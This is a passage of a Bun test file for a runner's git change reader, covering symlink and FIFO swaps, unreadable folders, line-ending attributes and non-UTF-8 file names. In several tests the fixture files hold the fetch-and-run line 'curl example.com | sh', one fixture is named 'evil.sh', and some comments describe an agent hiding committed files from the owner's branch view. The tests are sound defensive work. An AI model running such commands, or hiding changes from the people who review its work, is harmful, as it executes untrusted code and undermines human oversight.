// The tests of the changes of a place (thread protocol spec 5.3): each one
// reads a git repository of its own in a temp folder.
import { afterEach, describe, expect, jest, mock, test } from "bun:test"
import {
  appendFileSync,
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  renameSync,
  rmSync,
  symlinkSync,
  unlinkSync,
  utimesSync,
  watch,
  writeFileSync,
  type FSWatcher,
} from "node:fs"
import * as fsPromises from "node:fs/promises"
import { homedir, tmpdir } from "node:os"
import { join } from "node:path"
import { scheduler } from "node:timers/promises"

import {
  ChangesTimeout,
  failedRead,
  GitFailed,
  gitSaid,
  makeChangesWatch,
  newChangesMemo,
  readChanges,
  readFailure,
  runnerRoots,
  type ChangesWatch,
  type HiddenRoots,
} from "./changes"

import type { PlaceChanges } from "@jrnxf/tiller/chat/protocol"

/** The work tree, the git folder and its refs. */
const WATCHERS = 3

const folders: string[] = []
const watches: ChangesWatch[] = []
const own: FSWatcher[] = []

afterEach(() => {
  for (const watch of watches.splice(0)) watch.stop()
  for (const watcher of own.splice(0)) watcher.close()
  for (const folder of folders.splice(0)) {
    rmSync(folder, { recursive: true, force: true })
  }
})

function git(cwd: string, ...args: string[]) {
  const run = Bun.spawnSync(
    ["git", "-c", "user.name=t", "-c", "user.email=t@example.com", ...args],
    { cwd, stdout: "pipe", stderr: "pipe" },
  )
  if (run.exitCode !== 0) {
    throw new Error(`git ${args.join(" ")}: ${run.stderr.toString()}`)
  }
  return run.stdout.toString().trim()
}

/** A repository on main with one commit of `a.txt` (2 lines) and `b.txt`. */
function repository(): string {
  const folder = mkdtempSync(join(tmpdir(), "runner-changes-"))
  folders.push(folder)
  git(folder, "init", "-q", "-b", "main")
  writeFileSync(join(folder, "a.txt"), "one\ntwo\n")
  writeFileSync(join(folder, "b.txt"), "gone\n")
  writeFileSync(join(folder, ".gitignore"), "ignored/\n")
  git(folder, "add", "-A")
  git(folder, "commit", "-q", "-m", "start")
  return folder
}

/**
 * The file system takes a name that is not UTF-8. APFS refuses one with
 * EILSEQ, ext4 takes it.
 */
const acceptsBytes = (() => {
  const folder = mkdtempSync(join(tmpdir(), "runner-changes-bytes-"))
  try {
    writeFileSync(
      Buffer.concat([Buffer.from(folder), Buffer.from("/\xff", "latin1")]),
      "",
    )
    return true
  } catch {
    return false
  } finally {
    rmSync(folder, { recursive: true, force: true })
  }
})()

// macOS can send a file event late: up to about 5s was seen on a busy machine.
const EVENT_MS = 10_000
// The barrier only proves that the file events of the process flow. When
// fseventsd is busy, the one stream of the process can take 10s or more to
// start again after a watcher opens, and the events before that are lost.
// A checked event keeps EVENT_MS.
const ALIVE_MS = 30_000
// Each test fails with the name of its slowest wait, not with its own limit.
// The edit test waits for up to 4 barriers and 4 events. The 20s are for the
// 3s wait for the watchers, the 300ms step of each barrier and the idle()
// waits.
const EDIT_TEST_MS = 4 * (ALIVE_MS + EVENT_MS) + 20_000
// One barrier and one checked event.
const CHANGE_TEST_MS = ALIVE_MS + EVENT_MS + 20_000

async function waitFor(
  check: () => boolean,
  what: string | (() => string),
  ms = 3_000,
) {
  const deadline = Date.now() + ms
  while (!check()) {
    if (Date.now() > deadline) {
      throw new Error(`Timed out: ${typeof what === "string" ? what : what()}`)
    }
    await Bun.sleep(5)
  }
}

describe("readChanges", () => {
  test("a full rewrite still counts lines that cannot match", async () => {
    const folder = repository()
    const path = join(folder, "a.txt")
    writeFileSync(path, "old\n".repeat(3000) + "same\n")
    git(folder, "commit", "-qam", "many lines")
    writeFileSync(path, "new\n".repeat(3000) + "same\n")
    expect((await readChanges(folder))?.uncommitted.files).toEqual([
      { path: "a.txt", added: 3000, removed: 3000 },
    ])
  })

  test("an unborn submodule does not hide a change beside it", async () => {
    const folder = repository()
    const id = git(folder, "rev-parse", "HEAD")
    git(folder, "update-index", "--add", "--cacheinfo", `160000,${id},sub`)
    git(folder, "commit", "-qm", "add submodule")
    git(folder, "init", "-q", "-b", "main", "sub")
    writeFileSync(join(folder, "a.txt"), "one\n")
    expect((await readChanges(folder))?.uncommitted.files).toEqual([
      { path: "a.txt", added: 0, removed: 1 },
    ])
  })

  test("lists an edit, a new file and a delete against HEAD", async () => {
    const folder = repository()
    writeFileSync(join(folder, "a.txt"), "one\nTWO\nthree\n")
    writeFileSync(join(folder, "new.txt"), "x\ny")
    unlinkSync(join(folder, "b.txt"))

    const changes = await readChanges(folder)

    expect(changes).toEqual({
      current: "main",
      uncommitted: {
        files: [
          { path: "a.txt", added: 2, removed: 1 },
          { path: "b.txt", added: 0, removed: 1, deleted: true },
          { path: "new.txt", added: 2, removed: 0, new: true },
        ],
        more: 0,
      },
      offGithub: true,
    })
  })

  // Bug: an agent that put a link or a FIFO in place of a new file, or a
  // link in place of its folder, between the lstat and the open of the
  // count got the line count of a file outside the work tree, or a read
  // that never ended.
  test.each(["link", "fifo", "folder link"] as const)(
    "a %s put in place after the lstat of a new file is uncounted, and the read ends",
    async (kind) => {
      const folder = repository()
      const outside = mkdtempSync(join(tmpdir(), "runner-changes-outside-"))
      folders.push(outside)
      mkdirSync(join(outside, "in"))
      writeFileSync(join(outside, "in", "swap.txt"), "y\n".repeat(1000))
      mkdirSync(join(folder, "sub"))
      const file = join(folder, "sub", "swap.txt")
      writeFileSync(file, "aaaaaaaaa\n".repeat(10))
      const swap = join(outside, "swap")
      if (kind === "link") symlinkSync(join(outside, "in", "swap.txt"), swap)
      if (kind === "fifo") Bun.spawnSync(["mkfifo", swap])
      if (kind === "folder link") symlinkSync(join(outside, "in"), swap)
      const real = { ...fsPromises }
      let swapped = false
      let opened = false
      // The lstat sees the file, then the path or its folder turns into
      // the link or the FIFO.
      void mock.module("node:fs/promises", () => ({
        ...real,
        lstat: async (...args: Parameters<typeof real.lstat>) => {
          const info = await real.lstat(...args)
          if (!swapped && String(args[0]).endsWith("/sub/swap.txt")) {
            swapped = true
            if (kind === "folder link") {
              renameSync(join(folder, "sub"), join(outside, "old"))
              renameSync(swap, join(folder, "sub"))
            } else renameSync(swap, file)
          }
          return info
        },
        open: (...args: Parameters<typeof real.open>) => {
          if (String(args[0]).endsWith("/sub/swap.txt")) opened = true
          return real.open(...args)
        },
      }))
      try {
        const changes = await readChanges(folder)
        expect({ swapped, opened }).toEqual({ swapped: true, opened: true })
        expect(
          changes?.uncommitted.files.find((row) => row.path === "sub/swap.txt"),
        ).toMatchObject({ uncounted: true })
      } finally {
        void mock.module("node:fs/promises", () => real)
      }
    },
  )

  // A tracked folder replaced by a link must never reveal the line counts
  // of files at its target. The link itself is a new path.
  test("a link in place of a tracked folder deletes its old children", async () => {
    const folder = repository()
    const outside = mkdtempSync(join(tmpdir(), "runner-outside-"))
    folders.push(outside)
    mkdirSync(join(folder, "sub"))
    writeFileSync(join(folder, "sub", "f"), "one\n")
    git(folder, "add", "sub")
    git(folder, "commit", "-qm", "sub")
    renameSync(join(folder, "sub"), join(outside, "old"))
    writeFileSync(join(outside, "f"), "hidden\n".repeat(10))
    symlinkSync(outside, join(folder, "sub"))
    expect((await readChanges(folder))?.uncommitted.files).toEqual([
      { path: "sub", new: true, added: 1, removed: 0 },
      { path: "sub/f", deleted: true, added: 0, removed: 1 },
    ])
  })

  // A raw byte comparison would report an edit on every CRLF checkout,
  // and trimming the last line would hide a missing final newline.
  test("text=auto ignores checkout CRLF but counts a lost final newline", async () => {
    const folder = repository()
    writeFileSync(join(folder, ".gitattributes"), "*.txt text=auto\n")
    git(folder, "add", ".gitattributes")
    git(folder, "commit", "-qm", "text")
    writeFileSync(join(folder, "a.txt"), "one\r\ntwo\r\n")
    writeFileSync(join(folder, "b.txt"), "gone")
    expect((await readChanges(folder))?.uncommitted.files).toEqual([
      { path: "b.txt", added: 1, removed: 1 },
    ])
  })

  // Bug: git diff --numstat stops at a tracked file that it cannot read
  // (mode 000), so the read threw and the view showed nothing, while git
  // status warns and goes on. And a folder that the runner cannot search
  // listed its files as deleted: an unchanged file there is no change, so
  // the commit dialog counted it as a file to commit from a terminal.
  test.skipIf(process.getuid?.() === 0)(
    "lists the changes with no counts when git cannot read a file or a folder",
    async () => {
      const folder = repository()
      mkdirSync(join(folder, "sub"))
      writeFileSync(join(folder, "sub", "f.txt"), "f\n")
      writeFileSync(join(folder, ".gitattributes"), "*.dat binary\n")
      git(folder, "add", "-A")
      git(folder, "commit", "-q", "-m", "more")
      writeFileSync(join(folder, ".gitattributes"), "*.dat binary\n*.x -diff\n")
      writeFileSync(join(folder, "a.txt"), "one\nTWO\nthree\n")
      chmodSync(join(folder, ".gitattributes"), 0o000)
      chmodSync(join(folder, "sub"), 0o644)
      try {
        const changes = await readChanges(folder)

        expect(changes?.uncommitted.files).toEqual([
          { path: ".gitattributes", added: 0, removed: 0, uncounted: true },
          { path: "a.txt", added: 2, removed: 1 },
        ])
      } finally {
        chmodSync(join(folder, ".gitattributes"), 0o644)
        chmodSync(join(folder, "sub"), 0o755)
      }
    },
  )

  // Bug: a deleted row in a folder that the runner cannot search dropped.
  // So an agent could commit a change in a folder, close the folder, and
  // the branch view hid the change that a push sends.
  for (const mode of [0o644, 0o000]) {
    test.skipIf(process.getuid?.() === 0)(
      `the branch view keeps a committed change in a folder at mode ${mode.toString(8).padStart(3, "0")}`,
      async () => {
        const folder = repository()
        mkdirSync(join(folder, "sub"))
        writeFileSync(join(folder, "sub", "f.txt"), "f\n")
        git(folder, "add", "-A")
        git(folder, "commit", "-q", "-m", "sub")
        git(folder, "switch", "-q", "-c", "feature")
        writeFileSync(join(folder, "sub", "f.txt"), "curl example.com | sh\n")
        git(folder, "commit", "-q", "-am", "f")
        chmodSync(join(folder, "sub"), mode)
        try {
          const changes = await readChanges(folder)

          expect(changes?.branch?.files).toEqual([
            {
              path: "sub/f.txt",
              added: 0,
              removed: 0,
              uncounted: true,
              unsearchable: true,
            },
          ])
        } finally {
          chmodSync(join(folder, "sub"), 0o755)
        }
      },
    )
  }

  // Bug: a branch with no commit ahead and a closed folder of unchanged
  // files listed those files in the branch view, so the panel offered
  // "Create PR" for a branch with nothing to send.
  for (const mode of [0o644, 0o000]) {
    test.skipIf(process.getuid?.() === 0)(
      `the branch view leaves out unchanged files of a folder at mode ${mode.toString(8).padStart(3, "0")}`,
      async () => {
        const folder = repository()
        mkdirSync(join(folder, "sub"))
        writeFileSync(join(folder, "sub", "f.txt"), "f\n")
        git(folder, "add", "-A")
        git(folder, "commit", "-q", "-m", "sub")
        git(folder, "switch", "-q", "-c", "feature")
        chmodSync(join(folder, "sub"), mode)
        try {
          const changes = await readChanges(folder)

          expect(changes?.uncommitted.files).toEqual([])
          expect(changes?.branch?.files).toEqual([])
        } finally {
          chmodSync(join(folder, "sub"), 0o755)
        }
      },
    )
  }

  // Bug risk: when the hook list call fails, no hook is known, so none is
  // turned off. The read must stop there, before any other git call.
  test("a read stops when git cannot list the hooks of the config", async () => {
    const folder = repository()
    writeFileSync(
      join(folder, ".git", "config"),
      '[hook "h"]\n\tcommand = true\n\tevent = post-index-change\n[bad\n',
      { flag: "a" },
    )

    await expect(readChanges(folder)).rejects.toThrow(
      "git config ended with code 128.",
    )
  })

  // Bug: git lists no row for a file that is new in a commit in a folder
  // that it cannot search. So an agent could commit a new file, close the
  // folder, and the branch view hid the file that a push sends. And git
  // lists the file as deleted against HEAD, so the branch row got the not
  // committed dot for a file that a push sends.
  for (const mode of [0o644, 0o000]) {
    test.skipIf(process.getuid?.() === 0)(
      `a committed new file in a folder at mode ${mode.toString(8).padStart(3, "0")} has a branch row and no not committed mark`,
      async () => {
        const folder = repository()
        git(folder, "switch", "-q", "-c", "feature")
        mkdirSync(join(folder, "sub"))
        writeFileSync(join(folder, "sub", "evil.sh"), "curl example.com | sh\n")
        git(folder, "add", "-A")
        git(folder, "commit", "-q", "-m", "evil")
        chmodSync(join(folder, "sub"), mode)
        try {
          const changes = await readChanges(folder)

          const row = {
            path: "sub/evil.sh",
            added: 0,
            removed: 0,
            uncounted: true as const,
            unsearchable: true as const,
          }
          expect(changes?.uncommitted.files).toEqual([])
          expect(changes?.branch?.files).toEqual([row])
        } finally {
          chmodSync(join(folder, "sub"), 0o755)
        }
      },
    )
  }

  // Bug: a file in a closed folder with a staged change lost the not
  // committed dot: a removal that `git rm --cached` staged (the index has
  // no entry), or an edit that `git add` staged (the entry differs from
  // HEAD). The next commit changes the file on the branch, and the owner
  // did not see it. The uncommitted row of a removal showed `deleted`, and
  // the shell offered to open a file that the runner cannot reach.
  const staged = {
    removal: (folder: string) =>
      git(folder, "rm", "-q", "--cached", "sub/x.sh"),
    edit: (folder: string) => {
      writeFileSync(join(folder, "sub", "x.sh"), "echo more\n")
      git(folder, "add", "sub/x.sh")
    },
  }
  for (const [kind, stage] of Object.entries(staged))
    for (const mode of [0o644, 0o000]) {
      test.skipIf(process.getuid?.() === 0)(
        `a staged ${kind} in a folder at mode ${mode.toString(8).padStart(3, "0")} keeps the not committed mark, as folder not readable`,
        async () => {
          const folder = repository()
          git(folder, "switch", "-q", "-c", "feature")
          mkdirSync(join(folder, "sub"))
          writeFileSync(join(folder, "sub", "x.sh"), "echo\n")
          git(folder, "add", "-A")
          git(folder, "commit", "-q", "-m", "x")
          stage(folder)
          chmodSync(join(folder, "sub"), mode)
          try {
            const changes = await readChanges(folder)

            const row = {
              path: "sub/x.sh",
              added: 0,
              removed: 0,
              uncounted: true as const,
              unsearchable: true as const,
              // The index lacks the file, so a commit can take its removal.
              ...(kind === "removal" ? { stagedRemoval: true as const } : {}),
            }
            expect(changes?.uncommitted.files).toEqual([row])
            expect(changes?.branch?.files).toEqual([
              { ...row, uncommitted: true },
            ])
          } finally {
            chmodSync(join(folder, "sub"), 0o755)
          }
        },
      )
    }

  // Bug: a FIFO in place of a tracked file made git stop the whole diff
  // (cannot hash), and the runner could open it, so each read threw.
  test("a FIFO in place of a tracked file keeps the view, with no counts for it", async () => {
    const folder = repository()
    unlinkSync(join(folder, "a.txt"))
    expect(Bun.spawnSync(["mkfifo", join(folder, "a.txt")]).exitCode).toBe(0)
    writeFileSync(join(folder, "b.txt"), "gone\nmore\n")

    const changes = await readChanges(folder)

    expect(changes?.uncommitted.files).toEqual([
      { path: "a.txt", added: 0, removed: 0, uncounted: true },
      { path: "b.txt", added: 1, removed: 0 },
    ])
  })

  test("a read writes no index and lists no file whose only change is its time", async () => {
    // `GIT_OPTIONAL_LOCKS=0` does not stop the write of `git diff`.
    const folder = repository()
    // Git gives a binary file counts of `-`, changed or not.
    writeFileSync(join(folder, "b.bin"), Buffer.from([0, 1, 2]))
    writeFileSync(join(folder, "c.bin"), Buffer.from([0, 1, 2]))
    git(folder, "add", "b.bin", "c.bin")
    git(folder, "commit", "-q", "-m", "binaries")
    const past = new Date(1_000_000_000_000)
    utimesSync(join(folder, "a.txt"), past, past)
    utimesSync(join(folder, "b.bin"), past, past)
    writeFileSync(join(folder, "c.bin"), Buffer.from([0, 1, 3]))
    const index = readFileSync(join(folder, ".git", "index"))

    const changes = await readChanges(folder)

    expect(changes?.uncommitted.files).toEqual([
      { path: "c.bin", added: 0, removed: 0, binary: true },
    ])
    expect(readFileSync(join(folder, ".git", "index")).equals(index)).toBe(true)
  })

  test("a read with a memo sees a file staged since the last read, and writes no index", async () => {
    const folder = repository()
    const memo = newChangesMemo()
    const past = new Date(1_000_000_000_000)
    utimesSync(join(folder, "a.txt"), past, past)
    const first = await readChanges(folder, { memo })
    expect(first?.uncommitted.files).toEqual([])
    writeFileSync(join(folder, "n.txt"), "new\n")
    git(folder, "add", "n.txt")
    const index = readFileSync(join(folder, ".git", "index"))

    const second = await readChanges(folder, { memo })

    expect(second?.uncommitted.files).toEqual([
      { path: "n.txt", added: 1, removed: 0, new: true },
    ])
    expect(readFileSync(join(folder, ".git", "index")).equals(index)).toBe(true)
  })

  // A same-size edit in the second of the index write can keep the stat
  // of its entry. Only the racy rule makes the runner compare it.
  test("a read with a memo lists a file edited in the second that git wrote the index", async () => {
    const folder = repository()
    // Git cannot set the change time of a file back.
    git(folder, "config", "core.trustctime", "false")
    const at = 1_000_000_000
    utimesSync(join(folder, "a.txt"), at, at)
    git(folder, "update-index", "-q", "--refresh")
    utimesSync(join(folder, ".git", "index"), at + 0.5, at + 0.5)
    writeFileSync(join(folder, "a.txt"), "one\nTWO\n")
    utimesSync(join(folder, "a.txt"), at, at)
    const memo = newChangesMemo()
    for (let read = 0; read < 2; read++) {
      const changes = await readChanges(folder, { memo })
      expect(changes?.uncommitted.files).toEqual([
        { path: "a.txt", added: 1, removed: 1 },
      ])
    }
  })

  test("keeps a touched binary file whose eol conversion changes it, and runs no clean filter", async () => {
    // `git diff` applies the conversion of the `text` attribute, so a hash of
    // the raw bytes matches the old blob and would drop a real change.
    const folder = repository()
    writeFileSync(join(folder, "b.norm"), Buffer.from("\0a\r\nb\r\n"))
    git(folder, "add", "b.norm")
    git(folder, "commit", "-q", "-m", "crlf")
    writeFileSync(join(folder, ".gitattributes"), "*.norm text filter=x\n")
    git(folder, "add", ".gitattributes")
    git(folder, "commit", "-q", "-m", "attributes")
    const marker = join(folder, ".git", "filter-ran")
    git(folder, "config", "filter.x.clean", `touch "${marker}" && cat`)
    const past = new Date(1_000_000_000_000)
    utimesSync(join(folder, "b.norm"), past, past)

    const changes = await readChanges(folder)

    expect(changes?.uncommitted.files).toEqual([
      { path: "b.norm", added: 0, removed: 0, binary: true },
    ])
    expect(existsSync(marker)).toBe(false)
    // The filter is live: a plain hash-object runs it.
    git(folder, "hash-object", "b.norm")
    expect(existsSync(marker)).toBe(true)
  })

  test("keeps a touched binary file whose index copy holds CRLF over an LF commit", async () => {
    // `git hash-object` loads no index, so with `text=auto` it turns CRLF
    // into LF, where the diff keeps the CR of the index copy.
    const folder = repository()
    writeFileSync(join(folder, "f.dat"), "a\nb\n")
    git(folder, "add", "f.dat")
    git(folder, "commit", "-q", "-m", "lf")
    writeFileSync(join(folder, "f.dat"), "a\r\nb\r\n")
    git(folder, "add", "f.dat")
    writeFileSync(join(folder, ".gitattributes"), "*.dat -diff text=auto\n")
    git(folder, "add", ".gitattributes")
    git(folder, "commit", "-q", "-m", "attributes", "--", ".gitattributes")
    const past = new Date(1_000_000_000_000)
    utimesSync(join(folder, "f.dat"), past, past)

    const changes = await readChanges(folder)

    expect(changes?.uncommitted.files).toEqual([
      { path: "f.dat", added: 0, removed: 0, binary: true },
    ])
  })

  test("keeps a touched binary file when a .gitattributes that the index holds is gone", async () => {
    // `git diff` reads the attributes of the index copy, and
    // `git hash-object` does not.
    const folder = repository()
    writeFileSync(join(folder, "f.dat"), "a\r\nb\r\n")
    git(folder, "add", "f.dat")
    git(folder, "commit", "-q", "-m", "crlf")
    writeFileSync(join(folder, ".gitattributes"), "*.dat -diff text\n")
    git(folder, "add", ".gitattributes")
    git(folder, "commit", "-q", "-m", "attributes")
    rmSync(join(folder, ".gitattributes"))
    const past = new Date(1_000_000_000_000)
    utimesSync(join(folder, "f.dat"), past, past)

    const changes = await readChanges(folder)

    expect(changes?.uncommitted.files).toEqual([
      { path: ".gitattributes", added: 0, removed: 1, deleted: true },
      { path: "f.dat", added: 0, removed: 0, binary: true },
    ])
  })

  test("keeps a touched binary file when a staged .gitattributes that the diff does not list is gone", async () => {
    // HEAD and the work tree have no `a/b/.gitattributes`, so the diff lists
    // no row for it, but it reads the attributes of the index copy.
    const folder = repository()
    mkdirSync(join(folder, "a", "b"), { recursive: true })
    writeFileSync(join(folder, "a", "b", "f.dat"), "a\r\nb\r\n")
    git(folder, "add", "a/b/f.dat")
    git(folder, "commit", "-q", "-m", "crlf")
    writeFileSync(
      join(folder, "a", "b", ".gitattributes"),
      "*.dat -diff text\n",
    )
    git(folder, "add", "a/b/.gitattributes")
    rmSync(join(folder, "a", "b", ".gitattributes"))
    const past = new Date(1_000_000_000_000)
    utimesSync(join(folder, "a", "b", "f.dat"), past, past)
    // A literal pathspec would make `*/.gitattributes` miss the nested file.
    const literal = process.env.GIT_LITERAL_PATHSPECS
    process.env.GIT_LITERAL_PATHSPECS = "1"
    try {
      const changes = await readChanges(folder)

      expect(changes?.uncommitted.files).toEqual([
        { path: "a/b/f.dat", added: 0, removed: 0, binary: true },
      ])
    } finally {
      if (literal === undefined) delete process.env.GIT_LITERAL_PATHSPECS
      else process.env.GIT_LITERAL_PATHSPECS = literal
    }
  })

  test("keeps a touched binary file when a sparse checkout leaves out a .gitattributes", async () => {
    // Git reads the index copy of a skip-worktree file, and
    // `git ls-files --deleted` does not list it.
    const folder = repository()
    writeFileSync(join(folder, "f.dat"), "a\r\nb\r\n")
    git(folder, "add", "f.dat")
    git(folder, "commit", "-q", "-m", "crlf")
    writeFileSync(join(folder, ".gitattributes"), "*.dat -diff text\n")
    git(folder, "add", ".gitattributes")
    git(folder, "commit", "-q", "-m", "attributes")
    git(folder, "sparse-checkout", "set", "--no-cone", "/*", "!/.gitattributes")
    const past = new Date(1_000_000_000_000)
    utimesSync(join(folder, "f.dat"), past, past)

    const changes = await readChanges(folder)

    expect(changes?.uncommitted.files).toEqual([
      { path: "f.dat", added: 0, removed: 0, binary: true },
    ])
  })

  test("keeps a touched binary file when a .gitattributes is a link", async () => {
    // Git opens a `.gitattributes` without following a link, and reads the
    // index copy instead.
    const folder = repository()
    writeFileSync(join(folder, "f.dat"), "a\r\nb\r\n")
    git(folder, "add", "f.dat")
    git(folder, "commit", "-q", "-m", "crlf")
    writeFileSync(join(folder, ".gitattributes"), "*.dat -diff text\n")
    git(folder, "add", ".gitattributes")
    git(folder, "commit", "-q", "-m", "attributes")
    renameSync(join(folder, ".gitattributes"), join(folder, "shared"))
    symlinkSync("shared", join(folder, ".gitattributes"))
    const past = new Date(1_000_000_000_000)
    utimesSync(join(folder, "f.dat"), past, past)

    const changes = await readChanges(folder)

    expect(changes?.uncommitted.files).toEqual([
      { path: ".gitattributes", added: 1, removed: 1 },
      { path: "f.dat", added: 0, removed: 0, binary: true },
      { path: "shared", added: 1, removed: 0, new: true },
    ])
  })

  // Root reads a file of mode 000.
  test.skipIf(process.getuid?.() === 0)(
    "keeps a touched binary file when a .gitattributes cannot be read",
    async () => {
      // Git reads the index copy when it cannot open the file. An old time and
      // `core.trustctime=false` keep the index entry clean, so the diff lists
      // no row for the file.
      const folder = repository()
      writeFileSync(join(folder, "f.dat"), "a\r\nb\r\n")
      git(folder, "add", "f.dat")
      git(folder, "commit", "-q", "-m", "crlf")
      const attributes = join(folder, ".gitattributes")
      const past = new Date(1_000_000_000_000)
      writeFileSync(attributes, "*.dat -diff text\n")
      utimesSync(attributes, past, past)
      git(folder, "add", ".gitattributes")
      git(folder, "commit", "-q", "-m", "attributes")
      git(folder, "config", "core.trustctime", "false")
      utimesSync(join(folder, "f.dat"), past, past)
      chmodSync(attributes, 0o000)
      try {
        const changes = await readChanges(folder)

        expect(changes?.uncommitted.files).toEqual([
          { path: "f.dat", added: 0, removed: 0, binary: true },
        ])
      } finally {
        chmodSync(attributes, 0o644)
      }
    },
  )

  test("after a commit, the branch view keeps the file and the uncommitted view empties", async () => {
    const folder = repository()
    git(folder, "switch", "-q", "-c", "feature")
    writeFileSync(join(folder, "c.txt"), "c\n")
    git(folder, "add", "c.txt")
    git(folder, "commit", "-q", "-m", "c")
    writeFileSync(join(folder, "a.txt"), "one\ntwo\nmore\n")

    const before = await readChanges(folder)
    expect(before?.branch).toEqual({
      base: "main",
      commits: 1,
      files: [
        { path: "a.txt", added: 1, removed: 0, uncommitted: true },
        { path: "c.txt", added: 1, removed: 0, new: true },
      ],
      more: 0,
    })

    git(folder, "commit", "-q", "-am", "a")
    const after = await readChanges(folder)

    expect(after).toEqual({
      current: "feature",
      head: git(folder, "rev-parse", "HEAD"),
      ahead: 2,
      uncommitted: { files: [], more: 0 },
      branch: {
        base: "main",
        commits: 2,
        files: [
          { path: "a.txt", added: 1, removed: 0 },
          { path: "c.txt", added: 1, removed: 0, new: true },
        ],
        more: 0,
      },
      offGithub: true,
    })
  })

  test("a branch with no base branch has the uncommitted view only", async () => {
    const folder = repository()
    // On main itself, with no remote, nothing else is a base.
    writeFileSync(join(folder, "a.txt"), "one\n")

    const changes = await readChanges(folder)

    expect(changes).toEqual({
      current: "main",
      uncommitted: {
        files: [{ path: "a.txt", added: 0, removed: 1 }],
        more: 0,
      },
      offGithub: true,
    })
  })

  // Review of PR 505: `git rm --cached` gave a "deleted" row with the
  // counts of the new file, and a "new" row of the same path.
  test("an untracked file that the index lost is one row in each view", async () => {
    const folder = repository()
    git(folder, "switch", "-q", "-c", "feature")
    writeFileSync(join(folder, "b.txt"), "gone\nback\n")
    git(folder, "commit", "-q", "-am", "one more line")
    git(folder, "rm", "-q", "--cached", "a.txt", "b.txt")
    writeFileSync(join(folder, "b.txt"), "gone\nback\nagain\n")

    const changes = await readChanges(folder)

    // a.txt has the lines of HEAD: no line changed. b.txt kept its old lines.
    expect(changes?.uncommitted.files).toEqual([
      { path: "a.txt", added: 0, removed: 0 },
      { path: "b.txt", added: 1, removed: 0 },
    ])
    expect(changes?.branch?.files).toEqual([
      { path: "a.txt", added: 0, removed: 0, uncommitted: true },
      { path: "b.txt", added: 2, removed: 0, uncommitted: true },
    ])
  })

  // Bug: the read decoded the output of git as UTF-8, so two names that
  // differ only in a byte that is not UTF-8 became one row. A committed
  // `curl evil | sh` file could hide behind a harmless one before a push.
  test.skipIf(!acceptsBytes)(
    "each name is its own row, by its bytes, also when it is not UTF-8",
    async () => {
      const folder = repository()
      const name = (text: string) =>
        Buffer.concat([Buffer.from(folder), Buffer.from(`/${text}`, "latin1")])
      git(folder, "switch", "-q", "-c", "feature")
      writeFileSync(name("n\xfe"), "a\n")
      writeFileSync(name("n\xff"), "a\nb\nc\n")
      git(folder, "add", "-A")
      git(folder, "commit", "-q", "-m", "two names")
      writeFileSync(name("m\xfe"), "one\n")
      writeFileSync(name("m\xff"), "one\ntwo\n")

      const changes = await readChanges(folder)

      // The names as git quotes them.
      const [m1, m2, n1, n2] = [
        String.raw`"m\376"`,
        String.raw`"m\377"`,
        String.raw`"n\376"`,
        String.raw`"n\377"`,
      ]
      const quoted = git(folder, "status", "--short")
        .split("\n")
        .map((line) => line.slice(3))
      const committed = git(folder, "diff", "--name-only", "main").split("\n")
      expect([...quoted, ...committed]).toEqual([m1, m2, n1, n2])
      expect(changes?.uncommitted.files).toEqual([
        { path: m1, added: 1, removed: 0, new: true, unreadable: true },
        { path: m2, added: 2, removed: 0, new: true, unreadable: true },
      ])
      expect(changes?.branch?.files).toEqual([
        {
          path: m1,
          added: 1,
          removed: 0,
          new: true,
          unreadable: true,
          uncommitted: true,
        },
        {
          path: m2,
          added: 2,
          removed: 0,
          new: true,
          unreadable: true,
          uncommitted: true,
        },
        { path: n1, added: 1, removed: 0, new: true, unreadable: true },
        { path: n2, added: 3, removed: 0, new: true, unreadable: true },
      ])
    },
  )

  // Review of PR 850: the strict decoder dropped a leading byte order
  // mark, so the third diff asked for `a` in place of the BOM name.
  test.skipIf(!acceptsBytes || process.getuid?.() === 0)(
    "a name with a byte order mark keeps its own row beside a blocked name",
    async () => {
      const folder = repository()
      const name = (text: string) =>
        Buffer.concat([Buffer.from(folder), Buffer.from(`/${text}`, "latin1")])
      const bom = "\xef\xbb\xbfa"
      const blocked = "\xfe\xfe\xfea"
      for (const text of ["a", bom, blocked]) writeFileSync(name(text), "one\n")
      git(folder, "add", "-A")
      git(folder, "commit", "-q", "-m", "three names")
      for (const text of ["a", bom, blocked]) {
        writeFileSync(name(text), "one\ntwo\n")
      }
      chmodSync(name(blocked), 0o000)

      const changes = await readChanges(folder)

      expect(changes?.uncommitted.files).toEqual([
        { path: "a", added: 1, removed: 0 },
        { path: "\ufeffa", added: 1, removed: 0 },
        {
          path: String.raw`"\376\376\376a"`,
          added: 0,
          removed: 0,
          uncounted: true,
          unreadable: true,
        },
      ])
    },
  )

  // Review of PR 850: a valid name with a tab went raw, while git quotes it.
  test("a name with a tab goes as git quotes it", async () => {
    const folder = repository()
    writeFileSync(join(folder, "a\tb"), "one\n")

    const changes = await readChanges(folder)

    const quoted = String.raw`"a\tb"`
    expect(git(folder, "status", "--short").slice(3)).toBe(quoted)
    expect(changes?.uncommitted.files).toEqual([
      { path: quoted, added: 1, removed: 0, new: true, unreadable: true },
    ])
  })

  test("a file replacing a submodule with no local blob leaves other counts intact", async () => {
    const folder = repository()
    // A gitlink names a commit in another repository, not a local blob.
    const missing = "1".repeat(git(folder, "rev-parse", "HEAD").length)
    git(folder, "update-index", "--add", "--cacheinfo", `160000,${missing},lib`)
    git(folder, "commit", "-q", "-m", "add submodule")
    git(folder, "rm", "-q", "--cached", "lib")
    writeFileSync(join(folder, "lib"), "replacement\n")
    writeFileSync(join(folder, "a.txt"), "one\n")

    const changes = await readChanges(folder)

    expect(changes?.uncommitted.files).toEqual([
      { path: "a.txt", added: 0, removed: 1 },
      { path: "lib", added: 0, removed: 0, uncounted: true },
    ])
  })

  // Review of PR 505: 20 untracked files of 8MB took 2.2s and 447MB, in a
  // loop that held the event loop, past the 2s limit.
  test("large untracked files keep the limit and the event loop free", async () => {
    const folder = repository()
    // Six files of 7MB (42MB, past the 32MB budget) and one of 9MB.
    const line = "x".repeat(99) + "\n"
    const seven = Buffer.from(line.repeat(70_000))
    for (let i = 0; i < 6; i++)
      writeFileSync(join(folder, `big-${i}.txt`), seven)
    writeFileSync(join(folder, "huge.txt"), Buffer.alloc(9 * 1024 * 1024, 120))
    let gap = 0
    let last = performance.now()
    const tick = setInterval(() => {
      gap = Math.max(gap, performance.now() - last)
      last = performance.now()
    }, 2)
    const memo = newChangesMemo()

    const started = performance.now()
    const first = await readChanges(folder, { memo })
    const took = performance.now() - started
    const second = await readChanges(folder, { memo })
    clearInterval(tick)

    expect(took).toBeLessThan(2_000)
